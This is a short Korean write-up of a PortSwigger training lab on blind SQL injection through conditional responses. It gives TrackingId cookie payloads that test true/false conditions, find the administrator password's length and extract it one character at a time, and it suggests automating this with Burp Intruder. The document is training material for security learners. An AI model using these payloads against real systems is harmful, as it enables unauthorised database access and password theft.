# Blind SQLi: 조건부 응답

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

응답에 쿼리 결과가 직접 보이지 않을 때, "Welcome back" 문구 유무로 administrator 비밀번호를 한 글자씩 알아낸다.

## 정찰

`TrackingId` 쿠키가 쿼리에 들어가고, 결과가 있으면 "Welcome back"이 표시된다.

```
Cookie: TrackingId=xyz' AND '1'='1     → Welcome back 표시 (참)
Cookie: TrackingId=xyz' AND '1'='2     → 표시 안 됨 (거짓)
```

## 풀이

1. administrator 존재 확인.

   ```
   xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
   ```

2. 비밀번호 길이 찾기(이진 탐색).

   ```
   xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>20)='a
   ```

3. 한 글자씩 추출.

   ```
   xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
   ```

   `a`~`z`,`0`~`9`를 돌리며 "Welcome back"이 뜨는 문자를 찾고, 위치를 1씩 늘린다.

## 포인트

- Burp Intruder의 Cluster bomb으로 위치·문자를 자동화하면 빠르다.
- PostgreSQL은 `SUBSTRING`, Oracle은 `SUBSTR`.
